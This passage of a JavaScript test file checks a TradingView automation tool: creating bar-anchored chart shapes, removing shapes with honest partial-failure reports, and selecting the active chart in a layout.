  assert.deepEqual(plainResult(result.added), [
    { id: "shape-1", name: "text", spec_index: 0, bar_anchor: "verified" },
    { id: "shape-2", name: "rectangle", spec_index: 1, bar_anchor: "verified" },
  ]);
  assert.deepEqual(plainResult(chart.live.get("shape-2").getRawPoints().map((point) => point.index)), [target.index - 1, target.index]);
});

test("createChartShapes converts bar times on daily and monthly charts as on weekly ones", async () => {
  for (const resolution of ["1D", "D", "1W", "3M"]) {
    const chart = barChart({ resolution, step: 86_400 });
    const target = chart.items[4];
    const result = await new TradingView(inPageShapeCdp(chart)).createChartShapes([
      { shape: "text", points: [{ time: target.value[0], price: 1.3 }], text: "HH 1.30", bar_anchored: true },
    ]);
    assert.deepEqual(chart.conversions, [target.value[0]], resolution);
    assert.deepEqual(plainResult(chart.sent), [[target.value[0] + 7_200]], resolution);
    assert.equal(result.added[0].bar_anchor, "verified", resolution);
  }
});

test("createChartShapes without a bar-anchored request never reads bars or the resolution", async () => {
  const live = new Map();
  const chart = {
    resolution() { throw new Error("resolution must not be read"); },
    chartModel() { throw new Error("bars must not be read"); },
    getAllShapes() {
      return [...live.values()].map(({ id, name }) => ({ id, name }));
    },
    getShapeById(id) { return live.get(id); },
    createMultipointShape(points, options) {
      live.set("line", chartShape("line", options.shape, points, options.text));
      return "line";
    },
  };
  const result = await new TradingView(inPageShapeCdp(chart)).createChartShapes([
    { shape: "horizontal_line", points: [{ time: 100, price: 1.25 }], text: "ENTRY 1.25", bar_anchored: false },
  ]);
  assert.deepEqual(plainResult(result.added), [{ id: "line", name: "horizontal_line", spec_index: 0 }]);
});

test("removeChartShapes reports partial removal and errors without claiming remaining ids", async () => {
  const live = new Map([
    ["removed", chartShape("removed", "horizontal_line", [], "")],
    ["stuck", chartShape("stuck", "horizontal_line", [], "")],
  ]);
  const chart = {
    getAllShapes: () => [...live.values()].map(({ id, name }) => ({ id, name })),
    removeEntity(id) {
      if (id === "stuck") throw new Error("remove refused");
      live.delete(id);
    },
  };
  const result = await new TradingView(inPageShapeCdp(chart)).removeChartShapes(["removed", "stuck", "missing"]);
  assert.deepEqual(JSON.parse(JSON.stringify(result)), {
    requested: 3,
    removed: ["removed"],
    missing: ["missing"],
    failed: [{ id: "stuck", error: "remove refused" }],
  });
});

function inPageApiCdp(api) {
  let now = 0;
  class TestDate {
    static now() { return now; }
  }
  return {
    evaluate(expression) {
      return vm.runInNewContext(expression, {
        window: { TradingViewApi: api },
        Date: TestDate,
        setTimeout(callback, delay) {
          now += delay;
          callback();
          return 0;
        },
      });
    },
  };
}

test("setActiveChart selects a chart, waits for the selection and reads it back", async () => {
  let active = 1;
  let pending = null;
  let reads = 0;
  const calls = [];
  const api = {
    chartsCount: () => 2,
    activeChartIndex() {
      reads += 1;
      // The selection lands a few reads after the request.
      if (pending !== null && reads >= 4) {
        active = pending;
        pending = null;
      }
      return active;
    },
    setActiveChart(index) {
      calls.push(index);
      pending = index;
    },
  };
  const tv = new TradingView(inPageApiCdp(api));
  assert.deepEqual(JSON.parse(JSON.stringify(await tv.setActiveChart(0))), { active_index: 0, changed: true });
  assert.deepEqual(calls, [0]);
  assert.equal(active, 0);
  assert.ok(reads >= 4, "the selection is polled until it holds");
  assert.deepEqual(JSON.parse(JSON.stringify(await tv.setActiveChart(0))), { active_index: 0, changed: false });
  assert.deepEqual(calls, [0], "an already selected chart is not selected again");
});

test("setActiveChart refuses a chart outside the layout, a build without selection and a selection that does not hold", async () => {
  const calls = [];
  const stuck = { chartsCount: () => 2, activeChartIndex: () => 1, setActiveChart: (index) => { calls.push(index); } };
  await assert.rejects(() => new TradingView(inPageApiCdp(stuck)).setActiveChart(2), /chart index 2 is not in the layout/);
  assert.deepEqual(calls, []);
  await assert.rejects(() => new TradingView(inPageApiCdp(stuck)).setActiveChart(0), /the chart selection did not change to chart 0/);
  assert.deepEqual(calls, [0]);
  await assert.rejects(() => new TradingView(inPageApiCdp({ activeChartIndex: () => 1 })).setActiveChart(0),
    /this TradingView build cannot select a chart/);
  for (const bad of [-1, 1.5, Number.NaN, "0", undefined]) {
    assert.throws(() => new TradingView(inPageApiCdp(stuck)).setActiveChart(bad), /chartIndex must be a non-negative integer/);
  }
});

test("createChartShapes never claims an identical concurrent drawing on failure or without a unique returned id", async () => {
  const spec = { shape: "horizontal_line", points: [{ time: 100, price: 1.25 }], text: "ENTRY", overrides: {} };
  for (const mode of ["error", "missing", "different", "duplicate", "success"]) {
    const live = new Map();
    const chart = {
      getAllShapes: () => [...live.values()],
      getShapeById: id => live.get(id),
      async createMultipointShape(points, options) {
        live.set("foreign", chartShape("foreign", options.shape, points, options.text));
        if (mode === "error") throw new Error("create failed");
        if (mode === "missing") return;
        if (mode === "different") return "not-on-chart";
        live.set("own", chartShape("own", options.shape, points, options.text));
        return "own";
      },
    };
    const result = await new TradingView(inPageShapeCdp(chart)).createChartShapes(mode === "duplicate" ? [spec, spec] : [spec]);
    assert.deepEqual(Array.from(result.added, x => x.id), mode === "success" ? ["own"] : [], mode);
    assert.equal(result.unmatched_new, live.size - result.added.length);
    assert.equal(result.errors.length, mode === "error" ? 1 : 0);
  }
});

test("createChartShapes requires a fresh id and matching type, text, point count and prices", async () => {
  const spec = { shape: "horizontal_line", points: [{ time: 5, price: 100 }], text: "ENTRY" };
  for (const mode of ["existing", "type", "text", "count", "price"]) {
    const row = chartShape("id", mode === "type" ? "trend_line" : spec.shape,
      mode === "count" ? [] : mode === "price" ? [{ time: 5, price: 101 }] : spec.points,
      mode === "text" ? "OTHER" : spec.text);
    let exists = mode === "existing";
    const chart = {
      getAllShapes: () => exists ? [row] : [],
      getShapeById: () => row,
      createMultipointShape() { exists = true; return "id"; },
    };
    const result = await new TradingView(inPageShapeCdp(chart)).createChartShapes([spec]);
    assert.equal(result.added.length, 0, mode);
  }
});
